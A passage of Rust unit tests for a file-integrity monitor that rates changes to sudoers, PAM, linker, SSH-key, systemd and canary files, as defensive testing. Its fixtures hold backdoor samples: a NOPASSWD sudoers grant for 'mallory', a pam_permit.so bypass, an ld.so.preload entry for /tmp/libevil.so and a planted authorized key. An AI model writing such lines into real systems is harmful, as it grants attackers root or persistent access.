        assert_eq!(x.evidence["new_sha256"], split_fp(&fingerprint(&f)).0);
        assert!(
            x.key.ends_with(&fingerprint(&f)),
            "dedup key is per content"
        );
        assert!(x.title.contains("modified"));
        // Reverting is a change too, with a different key.
        std::fs::write(&f, "abc").unwrap();
        let back = pass(&wt, &mut st);
        assert_eq!(back.len(), 1);
        assert_ne!(back[0].key, x.key);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn new_file_and_subdirectory_in_watched_dir() {
        let d = tmpdir("newfile");
        let wt = watch(&d, "fim.systemd_unit", Severity::Medium);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty(), "empty dir is learned");
        std::fs::write(d.join("evil.service"), "[Service]\nExecStart=/tmp/x\n").unwrap();
        std::fs::create_dir(d.join("multi-user.target.wants")).unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 2);
        for x in &out {
            assert_eq!(
                (x.rule.as_str(), x.severity),
                ("fim.systemd_unit", Severity::Medium)
            );
            assert_eq!(x.evidence["change"], "created");
            assert_eq!(x.evidence["old_sha256"], ABSENT);
        }
        let sub = out
            .iter()
            .find(|x| x.evidence["path"].ends_with("wants"))
            .unwrap();
        assert_eq!(sub.evidence["new_sha256"], "dir");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn deletion_in_watched_dir_with_trailing_slash() {
        let d = tmpdir("trailing");
        std::fs::write(d.join("a.conf"), "1").unwrap();
        std::fs::write(d.join("b.conf"), "2").unwrap();
        let wt = Watch {
            path: format!("{}/", d.to_string_lossy()),
            rule: "fim.pam",
            severity: Severity::High,
            what: "PAM",
        };
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::remove_file(d.join("b.conf")).unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "deleted");
        assert!(out[0].evidence["path"].ends_with("b.conf"));
        assert_eq!(out[0].evidence["new_sha256"], ABSENT);
        assert!(
            !st.files.keys().any(|k| k.ends_with("b.conf")),
            "forgotten after reporting"
        );
        assert!(pass(&wt, &mut st).is_empty());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn watched_dir_created_after_baseline_reports_its_contents() {
        let d = tmpdir("appears");
        let sudoers_d = d.join("sudoers.d");
        let wt = watch(&sudoers_d, "fim.sudoers", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty(), "absent at baseline");
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::create_dir(&sudoers_d).unwrap();
        std::fs::write(
            sudoers_d.join("99-backdoor"),
            "mallory ALL=(ALL) NOPASSWD: ALL\n",
        )
        .unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(
            out.len(),
            1,
            "a new directory's contents are not learned silently"
        );
        assert_eq!(
            (out[0].rule.as_str(), out[0].severity),
            ("fim.sudoers", Severity::Critical)
        );
        assert_eq!(out[0].evidence["change"], "created");
        assert!(pass(&wt, &mut st).is_empty());
        // From now on it is a learned directory.
        std::fs::remove_file(sudoers_d.join("99-backdoor")).unwrap();
        assert_eq!(pass(&wt, &mut st)[0].evidence["change"], "deleted");
        let _ = std::fs::remove_dir_all(&d);
    }

    /// dpkg unpacks `README.dpkg-new` into /etc/sudoers.d and renames it into
    /// place; sudo never reads it.
    #[cfg(unix)] // paths as sudo writes them
    #[test]
    fn sudoers_files_that_sudo_skips_do_not_contain() {
        let d = tmpdir("sudoskip");
        let dir = d.join("sudoers.d");
        std::fs::create_dir(&dir).unwrap();
        let main = d.join("sudoers");
        let standard = format!(
            "# See the man page\n#includes are described there\nroot ALL=(ALL:ALL) ALL\n@includedir {}\n",
            dir.display()
        );
        std::fs::write(&main, &standard).unwrap();
        std::fs::write(dir.join("README"), "# v1\n").unwrap();
        let wt = watch(&dir, "fim.sudoers", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        let mut severity_of = |act: &dyn Fn()| {
            act();
            let out = pass(&wt, &mut st);
            assert!(!out.is_empty(), "always reported");
            out.iter().map(|f| f.severity).max().unwrap()
        };
        let evil = "mallory ALL=(ALL) NOPASSWD: ALL\n";
        for name in ["README.dpkg-new", "ops.rpmsave", "ops.tmp", "ops~"] {
            let f = dir.join(name);
            assert_eq!(
                severity_of(&|| std::fs::write(&f, evil).unwrap()),
                Severity::Medium,
                "{name} created"
            );
            assert_eq!(
                severity_of(&|| std::fs::remove_file(&f).unwrap()),
                Severity::Medium,
                "{name} deleted"
            );
        }
        // Renamed to a name sudo reads, or linked to from one.
        let staged = dir.join("x.conf");
        std::fs::write(&staged, evil).unwrap();
        severity_of(&|| ());
        assert_eq!(
            severity_of(&|| std::fs::rename(&staged, dir.join("x")).unwrap()),
            Severity::Critical
        );
        // Named by an include: sudo reads it after all.
        let by_name = format!("{standard}@include {}/y.conf\n", dir.display());
        let elsewhere = format!("{standard}#include /etc/sudoers.local\n");
        let relative = format!("{standard}  @include sudoers.d/y.conf\n");
        let quoted = format!("{standard}@include \"{}/y.conf\"\n", dir.display());
        let host = format!("{standard}@include {}/%h.conf\n", dir.display());
        let list = format!("{standard}@include {}/y.conf:z\n", dir.display());
        let nul = format!("{standard}@include {}/y.conf\0z\n", dir.display());
        let case = format!("{standard}@include {}/Y.CONF # ours\n", dir.display());
        for (n, text) in [by_name, elsewhere, relative, quoted, host, list, nul, case]
            .iter()
            .enumerate()
        {
            std::fs::write(&main, text).unwrap();
            assert_eq!(
                severity_of(&|| std::fs::write(dir.join("y.conf"), format!("{evil}#{n}")).unwrap()),
                Severity::Critical,
                "{text}"
            );
        }
        std::fs::write(&main, &standard).unwrap();
        assert_eq!(
            severity_of(&|| std::fs::write(dir.join("z"), "@include y.conf\n").unwrap()),
            Severity::Critical
        );
        assert_eq!(
            severity_of(&|| std::fs::write(dir.join("y.conf"), evil).unwrap()),
            Severity::Critical,
            "included by another drop-in"
        );
        std::fs::remove_file(dir.join("z")).unwrap();
        severity_of(&|| ());
        // No sudoers file to say what is read.
        std::fs::remove_file(&main).unwrap();
        assert_eq!(
            severity_of(&|| std::fs::write(dir.join("y.conf"), "#").unwrap()),
            Severity::Critical
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    /// macOS: /etc is a link, and sudoers names the real directory.
    #[cfg(unix)]
    #[test]
    fn sudoers_include_directory_through_a_link() {
        let d = tmpdir("sudolink");
        std::fs::create_dir_all(d.join("real/sudoers.d")).unwrap();
        std::os::unix::fs::symlink(d.join("real"), d.join("etc")).unwrap();
        let real = d.join("real/sudoers.d");
        std::fs::write(
            d.join("real/sudoers"),
            format!("#includedir {}\n", real.display()),
        )
        .unwrap();
        let wt = watch(&d.join("etc/sudoers.d"), "fim.sudoers", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::write(real.join("ops.tmp"), "x").unwrap();
        assert_eq!(pass(&wt, &mut st)[0].severity, Severity::Medium);
        std::fs::write(real.join("ops"), "x").unwrap();
        assert_eq!(pass(&wt, &mut st)[0].severity, Severity::Critical);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn only_sudoers_skips_names_with_a_dot() {
        let d = tmpdir("pamdot");
        let wt = watch(&d, "fim.pam", Severity::High);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::write(d.join("sshd.x"), "auth sufficient pam_permit.so").unwrap();
        assert_eq!(pass(&wt, &mut st)[0].severity, Severity::High);
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The names dpkg, rpm and pacman use on the way to the real one (a sudo
    /// update on Debian 13 isolated a host over `sudo.dpkg-new`).
    #[cfg(unix)]
    #[test]
    fn package_leftovers_in_pam_d_do_not_page_as_a_changed_stack() {
        let d = tmpdir("pampkg");
        std::fs::write(d.join("sudo"), "@include common-auth\n").unwrap();
        std::fs::create_dir(d.join("sub")).unwrap();
        let wt = watch(&d, "fim.pam", Severity::High);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        let mut severity_of = |act: &dyn Fn()| {
            act();
            let out = pass(&wt, &mut st);
            assert!(!out.is_empty(), "always reported");
            out.iter().map(|f| f.severity).max().unwrap()
        };
        let evil = "auth sufficient pam_permit.so\n";
        for name in [
            "sudo.dpkg-new",
            "sudo.dpkg-dist",
            "sudo.rpmnew",
            "sudo;65a1b2c3",
            "sudo.pacnew",
            "common-auth.pam-new",
        ] {
            let f = d.join(name);
            assert_eq!(
                severity_of(&|| std::fs::write(&f, evil).unwrap()),
                Severity::Medium,
                "{name} created"
            );
            assert_eq!(
                severity_of(&|| std::fs::remove_file(&f).unwrap()),
                Severity::Medium,
                "{name} deleted"
            );
        }
        // Names that only look similar are services like any other.
        for name in [
            "sudo.x",
            "sudo~",
            "sudo.dpkg-new.x",
            "sudo.dpkg-newer",
            "sudo;65a1b2",
            "sudo;65a1b2cz",
            ".dpkg-new",
            ";65a1b2c3",
        ] {
            assert_eq!(
                severity_of(&|| std::fs::write(d.join(name), evil).unwrap()),
                Severity::High,
                "{name}"
            );
        }
        // Put in place: the real file changed.
        let staged = d.join("sudo.dpkg-new");
        assert_eq!(
            severity_of(&|| std::fs::write(&staged, evil).unwrap()),
            Severity::Medium
        );
        assert_eq!(
            severity_of(&|| std::fs::rename(&staged, d.join("sudo")).unwrap()),
            Severity::High
        );
        // Included by a service that was there before.
        for (n, line) in [
            "@include sshd.dpkg-new",
            "auth include sshd.dpkg-new",
            "auth substack /etc/pam.d/SSHD.dpkg-new",
            "auth include sshd.dpkg-\\\nnew",
        ]
        .iter()
        .enumerate()
        {
            std::fs::write(d.join("login"), line).unwrap();
            severity_of(&|| ());
            assert_eq!(
                severity_of(
                    &|| std::fs::write(d.join("sshd.dpkg-new"), format!("{evil}#{n}")).unwrap()
                ),
                Severity::High,
                "{line}"
            );
        }
        // Too much to read: cannot tell.
        std::fs::write(d.join("login"), "#".repeat(300 * 1024)).unwrap();
        severity_of(&|| ());
        assert_eq!(
            severity_of(&|| std::fs::write(d.join("su.dpkg-new"), evil).unwrap()),
            Severity::High
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    /// A libc6 upgrade unpacks `x86_64-linux-gnu.conf.dpkg-new` into
    /// /etc/ld.so.conf.d; ld.so.conf includes only `*.conf`.
    #[cfg(unix)]
    #[test]
    fn linker_files_that_no_include_matches_do_not_contain() {
        let d = tmpdir("ldconf");
        let dir = d.join("ld.so.conf.d");
        std::fs::create_dir(&dir).unwrap();
        std::fs::create_dir(dir.join("sub")).unwrap();
        let main = d.join("ld.so.conf");
        let debian = format!("include {}/*.conf\n\n", dir.display());
        std::fs::write(&main, &debian).unwrap();
        std::fs::write(dir.join("libc.conf"), "# libc\n/usr/local/lib\n").unwrap();
        let wt = watch(&dir, "fim.ld_preload", Severity::High);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        let mut severity_of = |act: &dyn Fn()| {
            act();
            let out = pass(&wt, &mut st);
            assert!(!out.is_empty(), "always reported");
            out.iter().map(|f| f.severity).max().unwrap()
        };
        let evil = "/tmp/evil\n";
        let staged = dir.join("libc.conf.dpkg-new");
        // As Debian, Fedora and a commented file write it.
        for text in [
            debian.clone(),
            "include ld.so.conf.d/*.conf\n".into(),
            format!("{debian}# include ld.so.conf.d/*\n/opt/lib # include x\nincludes *\n"),
        ] {
            std::fs::write(&main, &text).unwrap();
            assert_eq!(
                severity_of(&|| std::fs::write(&staged, evil).unwrap()),
                Severity::Medium,
                "created: {text}"
            );
            assert_eq!(
                severity_of(&|| std::fs::remove_file(&staged).unwrap()),
                Severity::Medium,
                "deleted: {text}"
            );
        }
        // Put in place, or created under a name that is read.
        severity_of(&|| std::fs::write(&staged, evil).unwrap());
        assert_eq!(
            severity_of(&|| std::fs::rename(&staged, dir.join("libc.conf")).unwrap()),
            Severity::High
        );
        assert_eq!(
            severity_of(&|| std::fs::write(dir.join("x.conf"), evil).unwrap()),
            Severity::High
        );
        // Included after all, or too unusual to tell.
        for (n, line) in [
            "include ld.so.conf.d/*",
            "include\tld.so.conf.d/*.conf ld.so.conf.d/libc.conf.dpkg-new",
            "  include ld.so.conf.d/libc*new",
            "include ld.so.conf.d/*.dpkg-???",
            "include ld.so.conf.d/*.conf*",
            "include ld.so.conf.d/*c*new",
            "include ld.so.conf.*/*.conf",
            "include /etc/ld-elsewhere.conf",
        ]
        .iter()
        .enumerate()
        {
            std::fs::write(&main, line).unwrap();
            assert_eq!(
                severity_of(&|| std::fs::write(&staged, format!("{evil}#{n}")).unwrap()),
                Severity::High,
                "{line}"
            );
        }
        // Included by a file in the directory.
        std::fs::write(&main, &debian).unwrap();
        severity_of(&|| std::fs::write(dir.join("x.conf"), "include *.dpkg-new\n").unwrap());
        assert_eq!(
            severity_of(&|| std::fs::write(&staged, evil).unwrap()),
            Severity::High
        );
        severity_of(&|| std::fs::remove_file(dir.join("x.conf")).unwrap());
        // Nothing to tell by.
        std::fs::remove_file(&main).unwrap();
        assert_eq!(
            severity_of(&|| std::fs::write(&staged, "/tmp/other\n").unwrap()),
            Severity::High
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn glob_picks_up_keys_created_for_existing_users() {
        let d = tmpdir("globkeys");
        std::fs::create_dir_all(d.join("alice/.ssh")).unwrap();
        std::fs::create_dir_all(d.join("bob")).unwrap();
        std::fs::write(d.join("alice/.ssh/authorized_keys"), "k1").unwrap();
        let wt = Watch {
            path: format!("{}/*/.ssh/authorized_keys", d.to_string_lossy()),
            rule: "fim.authorized_keys",
            severity: Severity::Critical,
            what: "user SSH authorized keys",
        };
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::create_dir_all(d.join("bob/.ssh")).unwrap();
        std::fs::write(d.join("bob/.ssh/authorized_keys"), "attacker key").unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "created");
        assert!(out[0].evidence["path"].contains("bob"));
        assert_eq!(out[0].severity, Severity::Critical);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn permission_change_that_blocks_reading_is_a_modification() {
        use std::os::unix::fs::PermissionsExt;
        let d = tmpdir("perm");
        let f = d.join("shadow");
        std::fs::write(&f, "root:*:19000:0:99999:7:::\n").unwrap();
        let wt = watch(&f, "fim.shadow", Severity::Medium);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o000)).unwrap();
        // SAFETY: geteuid has no preconditions.
        let root = unsafe { libc::geteuid() } == 0;
        let out = pass(&wt, &mut st);
        // Root still reads the content: for it the mode is what changed.
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].rule, "fim.shadow");
        if !root {
            assert_eq!(out[0].severity, Severity::Medium);
            assert_eq!(out[0].evidence["change"], "modified");
            assert_eq!(out[0].evidence["new_sha256"], "unreadable:PermissionDenied");
        }
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o600)).unwrap();
        let back = pass(&wt, &mut st);
        assert_eq!(back.len(), 1, "readable again: one more change");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn symlink_swap_is_a_modification() {
        let d = tmpdir("symlink");
        let f = d.join("ld.so.preload");
        std::fs::write(&f, "").unwrap();
        std::fs::write(d.join("evil"), "/tmp/libevil.so\n").unwrap();
        let wt = watch(&f, "fim.ld_preload", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::remove_file(&f).unwrap();
        std::os::unix::fs::symlink(d.join("evil"), &f).unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "modified");
        // A dangling link reads as absent.
        std::fs::remove_file(d.join("evil")).unwrap();
        assert_eq!(pass(&wt, &mut st)[0].evidence["change"], "deleted");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn canaries_are_separate_and_critical() {
        let d = tmpdir("canary");
        let c = d.join("passwords.xlsx");
        let w = d.join("watched.conf");
        std::fs::write(&c, "decoy").unwrap();
        std::fs::write(&w, "x").unwrap();
        let fim = fim_for(
            vec![w.to_string_lossy().to_string()],
            vec![c.to_string_lossy().to_string()],
        );
        let mut st = State::default();
        assert!(fim.scan_canaries(&mut st).is_empty());
        assert!(fim.scan(&mut st).is_empty());
        std::fs::write(&c, "opened and saved").unwrap();
        std::fs::write(&w, "y").unwrap();
        let can = fim.scan_canaries(&mut st);
        assert_eq!(can.len(), 1, "canary pass ignores ordinary watches");
        assert_eq!(
            (can[0].rule.as_str(), can[0].severity),
            ("canary.tripped", Severity::Critical)
        );
        let reg = fim.scan(&mut st);
        assert_eq!(reg.len(), 1, "full pass ignores canaries");
        assert_eq!(reg[0].rule, "fim.watched");
        std::fs::remove_file(&c).unwrap();
        assert_eq!(fim.scan_canaries(&mut st)[0].evidence["change"], "deleted");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn default_watches_can_be_disabled() {
        let cfg = Config::default();
        let with = Fim::new(&cfg);
        assert_eq!(with.watches.len(), default_watches().len());
        // A named path is not left to a rule that is off, nor taken from one
        // that is on.
        let mut cfg = Config::default();
        cfg.watch.files = vec!["/x".into()];
        let named = Fim::new(&cfg);
        let at = named.watches.iter().position(|w| w.path == "/x").unwrap();
        let on = |w: &Watch| crate::detect::rule_active(&cfg, w.rule);
        assert!(named.watches[..at].iter().all(on));
        assert!(!named.watches[at..].iter().any(on));
        assert_eq!(named.watches.len(), default_watches().len() + 1);
        let without = fim_for(vec!["/x".into()], vec![]);
        assert_eq!(without.watches.len(), 1);
        assert!(without.canaries.is_empty());
        if cfg!(any(target_os = "linux", target_os = "macos")) {
            let d = default_watches();
            let rule = |path: &str| {
                d.iter()
                    .find(|w| w.path == path)
                    .map(|w| (w.rule, w.severity))
            };
            assert_eq!(
                rule("/etc/sudoers"),
                Some(("fim.sudoers", Severity::Critical))
            );
            assert!(d
                .iter()
                .filter(|w| w.rule == "fim.authorized_keys")
                .all(
                    |w| w.path.ends_with("authorized_keys") || w.path.ends_with("authorized_keys2")
                ));
        }
    }

    #[test]
    fn expand_globs() {
        let d = tmpdir("expand");
        for u in ["carol", "alice", "bob"] {
            std::fs::create_dir_all(d.join(u)).unwrap();
        }
        let ds = d.to_string_lossy().to_string();
        // A trailing "*" lists the directory, sorted.
        let got = expand(&format!("{}/*", ds));
        let names: Vec<_> = got
            .iter()
            .map(|p| p.file_name().unwrap().to_string_lossy().to_string())
            .collect();
        assert_eq!(names, vec!["alice", "bob", "carol"]);
        // Paths below the glob need not exist; they are checked as absent.
        let got = expand(&format!("{}/*/.ssh/authorized_keys", ds));
        assert_eq!(got.len(), 3);
        assert!(got.iter().all(|p| !p.exists()));
        // Only a whole "*" component is a glob; only the first one expands.
        assert_eq!(
            expand(&format!("{}/*.conf", ds)),
            vec![PathBuf::from(format!("{}/*.conf", ds))]
        );
        let two = expand(&format!("{}/*/x/*/y", ds));
        assert_eq!(two.len(), 3);
        assert!(two[0].ends_with("alice/x/*/y"));
        // A glob under a missing directory expands to nothing.
        assert!(expand(&format!("{}/missing/*/k", ds)).is_empty());
        let _ = std::fs::remove_dir_all(&d);
    }

    /// A link in a home can lead through /proc/<pid>/cwd into a file system of
    /// that user's own. Other links work as ever.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_way_through_another_process_is_not_taken() {
        use std::os::unix::fs::symlink;
        let d = tmpdir("through").canonicalize().unwrap();
        std::fs::create_dir_all(d.join("home/.ssh")).unwrap();
        std::fs::write(d.join("home/.ssh/keys"), "k").unwrap();
        symlink("home", d.join("plain")).unwrap();
        symlink("home/.ssh/keys", d.join("file")).unwrap();
        let through = format!("/proc/{}/root{}/home", std::process::id(), d.display());
        symlink(&through, d.join("magic")).unwrap();
        if hold_outside(libc::AT_FDCWD, &d, 0).is_none() {
            return; // (before Linux 3.8)
        }
        for p in [d.join("home"), d.join("plain")] {
            assert!(look(&p).unwrap().is_dir());
            assert_eq!(real(&p).unwrap(), d.join("home"));
            let names: Vec<_> = list(&p.join(".ssh"))
                .unwrap()
                .map(|e| e.unwrap().file_name())
                .collect();
            assert_eq!(names, ["keys"]);
            assert_ne!(fingerprint(&p.join(".ssh/keys")), ABSENT);
            assert_eq!(fingerprint(&p.join(".ssh/none")), ABSENT);
        }
        assert_eq!(link(&d.join("file")).unwrap(), Path::new("home/.ssh/keys"));
        assert!(link(&d.join("home/.ssh/keys")).is_err());
        let m = d.join("magic");
        // The link itself can be read, but nothing behind it is touched.
        assert_eq!(link(&m).unwrap(), Path::new(&through));
        assert!(look(&m).is_err() && real(&m).is_err() && list(&m).is_err());
        assert!(link(&m.join(".ssh/keys")).is_err());
        assert_eq!(fingerprint(&m.join(".ssh/keys")), "special");
        std::fs::remove_dir_all(&d).unwrap();
    }

    /// With and without the help of the kernel, the same is found, or the same
    /// is wrong.
    #[cfg(target_os = "linux")]
    #[test]
    fn walking_by_hand_leads_to_the_same() {
        use std::os::{fd::AsRawFd, unix::fs::symlink, unix::fs::MetadataExt};
        if !crate::detect::extended::places::user_namespaces() {
            return; // Not used there, and does not work before 2.6.39.
        }
        let d = tmpdir("by-hand").canonicalize().unwrap();
        std::fs::create_dir_all(d.join("a/b")).unwrap();
        std::fs::write(d.join("a/b/file"), "k").unwrap();
        let me = format!("/proc/{}", std::process::id());
        let abs = d.join("a/b").display().to_string();
        // Nobody waits for it, so it stays there without a directory.
        let mut ended = std::process::Command::new("true").spawn().unwrap();
        let ended_at = format!("/proc/{}", ended.id());
        while !std::fs::read_to_string(format!("{ended_at}/stat"))
            .unwrap()
            .contains(") Z ")
        {
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
        for (name, to) in [
            ("rel", "a/b"),
            ("rel-slash", "a/b/"),
            ("rel-dot", "a/b/."),
            ("up", "a/../a/b/../../a/b/file"),
            ("abs", abs.as_str()),
            ("chain", "rel/file"),
            ("chain-abs", "abs/file"),
            ("file-slash", "a/b/file/"),
            ("dangling", "a/none"),
            ("loop", "loop2"),
            ("loop2", "loop"),
            ("self", "/proc/self/status"),
            ("mounts", "/proc/mounts"),
            ("net", "/proc/net/dev"),
            ("top", "/../../proc/version"),
            ("cwd", &format!("{me}/cwd")),
            ("cwd-below", &format!("{me}/cwd/src")),
            ("cwd-self", "/proc/self/cwd"),
            ("exe", &format!("{me}/exe")),
            ("fd", &format!("{me}/fd/0")),
            ("ns", &format!("{me}/ns/mnt")),
            ("ended", &format!("{ended_at}/cwd")),
            ("ended-below", &format!("{ended_at}/root/etc")),
            (
                "task",
                &format!("{me}/task/{}/root/etc", std::process::id()),
            ),
        ] {
            symlink(to, d.join(name)).unwrap();
        }
        // As many links as are followed, and one more.
        symlink("a/b/file", d.join("n1")).unwrap();
        for n in 2..=41 {
            symlink(format!("n{}", n - 1), d.join(format!("n{n}"))).unwrap();
        }
        let dir = std::fs::File::open(&d).unwrap();
        let mut paths: Vec<PathBuf> = std::fs::read_dir(&d)
            .unwrap()
            .map(|e| e.unwrap().file_name().into())
            .collect();
        for more in [
            "",
            ".",
            "..",
            "/",
            "//",
            "a",
            "a/",
            "a/.",
            "a//b/./file",
            "a/b/file/",
            "a/b/file/x",
            "a/b/file/..",
            "none",
            "none/x",
            "none/..",
            "rel/../b/file",
            "./rel/",
            "/proc/self",
            "/proc/self/",
            "/proc/self/exe",
            "/proc/self/cwd/",
            "/proc/self/cwd/..",
            "/proc/thread-self",
            "/proc/thread-self/root/etc",
            "/etc/../etc/passwd",
            "/sys/class/net/lo/address",
        ] {
            paths.push(more.into());
        }
        for p in paths.clone() {
            paths.push(p.join("file"));
            paths.push(p.join(""));
            paths.push(d.join(p));
        }
        const NOFOLLOW: i32 = libc::O_NOFOLLOW;
        const DIRECTORY: i32 = libc::O_DIRECTORY;
        let told = |r: std::io::Result<std::fs::File>| match r {
            Ok(f) => {
                let m = f.metadata().unwrap();
                Ok((m.dev(), m.ino(), m.mode()))
            }
            Err(e) => Err(e.raw_os_error()),
        };
        // (Then there is nothing to compare with: before 5.6.)
        let how = [libc::O_PATH as u64, 0, 0];
        // SAFETY: valid pointers, and the size of what the second one is to.
        let fd = unsafe { libc::syscall(437, dir.as_raw_fd(), c".".as_ptr(), how.as_ptr(), 24) };
        let known = fd >= 0;
        if known {
            // SAFETY: just opened, and nobody else has it.
            unsafe { libc::close(fd as i32) };
        }
        let mut refused = 0;
        for p in &paths {
            for more in [0, NOFOLLOW, DIRECTORY, NOFOLLOW | DIRECTORY] {
                let got = told(hold_by_hand(dir.as_raw_fd(), p, more));
                refused += usize::from(got == Err(Some(libc::ELOOP)));
                if known {
                    let want = told(hold_outside(dir.as_raw_fd(), p, more).unwrap());
                    assert_eq!(got, want, "{} {more:o}", p.display());
                }
            }
        }
        assert!(refused > 50, "{refused}");
        ended.wait().unwrap();
        let by_hand = |p: &str| hold_by_hand(dir.as_raw_fd(), Path::new(p), 0);
        for p in [
            "cwd",
            "cwd-below",
            "cwd-self",
            "exe",
            "fd",
            "ns",
            "task",
            "n41",
        ] {
            let e = by_hand(p).unwrap_err();
            assert_eq!(e.raw_os_error(), Some(libc::ELOOP), "{p}");
        }
        for p in ["n40", "chain", "chain-abs", "up"] {
            let m = by_hand(p).unwrap().metadata().unwrap();
            assert_eq!(m.ino(), d.join("a/b/file").metadata().unwrap().ino());
        }
        assert!(by_hand("self").is_ok() && by_hand("net").is_ok() && by_hand("mounts").is_ok());
        // Longer than the kernel takes, and longer than it is worth: without
        // walking there.
        let code = |p: &str| by_hand(p).unwrap_err().raw_os_error();
        assert_eq!(code(&"a/../".repeat(820)), Some(libc::ENAMETOOLONG));
        assert_eq!(code(&"a/../".repeat(800)), Some(libc::ELOOP));
        assert!(by_hand(&"a/../".repeat(200)).is_ok());
        // A process that stands so deep that the kernel cannot say where.
        let name = "x".repeat(250);
        let make = format!(
            "n={name}; i=0; while [ $i -lt 20 ]; do mkdir $n && cd -P $n || exit; i=$((i+1)); done; echo k > keys; echo; read x"
        );
        use std::io::Read;
        let pipe = std::process::Stdio::piped;
        let mut deep = std::process::Command::new("/bin/sh");
        let deep = deep.args(["-c", &make]).current_dir(&d);
        let mut deep = deep.stdin(pipe()).stdout(pipe()).spawn().unwrap();
        let ready = deep.stdout.take().unwrap().read(&mut [0]).unwrap();
        if ready == 1 {
            let cwd = format!("/proc/{}/cwd", deep.id());
            symlink(format!("{cwd}/keys"), d.join("deep")).unwrap();
            for (p, more) in [("deep", 0), (cwd.as_str(), 0), (cwd.as_str(), NOFOLLOW)] {
                let got = told(hold_by_hand(dir.as_raw_fd(), Path::new(p), more));
                let link = more == NOFOLLOW;
                assert!(
                    got.is_ok() == link && (link || got == Err(Some(libc::ELOOP))),
                    "{got:?}"
                );
                if known {
                    let want = told(hold_outside(dir.as_raw_fd(), Path::new(p), more).unwrap());
                    assert_eq!(got, want, "{p} {more:o}");
                }
            }
        }
        drop(deep.stdin.take());
        deep.wait().unwrap();
        std::fs::remove_dir_all(&d).unwrap();
    }

    /// Put `n` empty files into a directory.
    fn fill(d: &Path, n: usize) {
        for i in 0..n {
            std::fs::write(d.join(format!("f{}", i)), "").unwrap();
        }
    }

    #[test]
    fn expand_caps_huge_directories() {
        let d = tmpdir("cap");
        let pat = d.join("*").to_string_lossy().into_owned();
        fill(&d, MAX_DIR_ENTRIES);
        // Exactly as many as are looked at: that is all of them.
        let (paths, listed) = expand_listed(&pat);
        assert_eq!(paths.len(), MAX_DIR_ENTRIES);
        assert_eq!(listed, Some((pat.clone(), Listed::All)));
        fill(&d, MAX_DIR_ENTRIES + 1);
        let (paths, listed) = expand_listed(&pat);
        assert_eq!(paths.len(), MAX_DIR_ENTRIES);
        assert_eq!(listed, Some((pat, Listed::Part)));
        let _ = std::fs::remove_dir_all(&d);
    }

    /// Homes outside /home, from the list of accounts.
    #[cfg(unix)]
    #[test]
    fn very_many_accounts_are_capped() {
        let passwd = |n: usize| -> String {
            (0..n)
                .map(|i| format!("u{i}:x:{i}:1::/srv/u{i}:/bin/sh\n"))
                .collect()
        };
        assert_eq!(other_homes(&passwd(MAX_DIR_ENTRIES)).1, Listed::All);
        let (homes, listed) = other_homes(&passwd(MAX_DIR_ENTRIES + 1));
        assert_eq!((homes.len(), listed), (MAX_DIR_ENTRIES, Listed::Part));
    }

    /// Files beyond the limit are not watched: the operator is told of the
    /// paths concerned, and of no others.
    #[test]
    fn paths_watched_only_in_part_are_named() {
        const HOUR: Duration = Duration::from_secs(3600);
        let d = tmpdir("partly");
        let sub = |n: &str| {
            let p = d.join(n);
            std::fs::create_dir_all(&p).unwrap();
            p.to_string_lossy().into_owned()
        };
        let (full, over, users, spool) = (sub("full"), sub("over"), sub("users"), sub("spool"));
        fill(Path::new(&full), MAX_DIR_ENTRIES);
        fill(Path::new(&over), MAX_DIR_ENTRIES + 1);
        fill(Path::new(&users), MAX_DIR_ENTRIES + 1);
        fill(Path::new(&spool), MAX_DIR_ENTRIES + 1);
        let keys = |u: &str| format!("{}/*/{}", users, u);
        let mut fim = fim_for(
            vec![full, over.clone(), keys("a"), keys("b"), sub("few")],
            vec![spool.clone()],
        );
        // (Only these: the host that runs the test may have such paths too.)
        fim.watches.retain(|w| w.rule == "fim.watched");
        let mut st = State::default();
        assert_eq!(
            fim.partly_watched(HOUR),
            PartlyWatched {
                limit: 2000,
                ..Default::default()
            }
        );
        fim.scan_canaries(&mut st);
        assert_eq!(fim.partly_watched(HOUR).paths, std::slice::from_ref(&spool));
        fim.scan(&mut st);
        // Two patterns over the same directory are one path to look at.
        let all = [over.clone(), spool.clone(), format!("{}/*", users)];
        assert_eq!(fim.partly_watched(HOUR).paths, all);

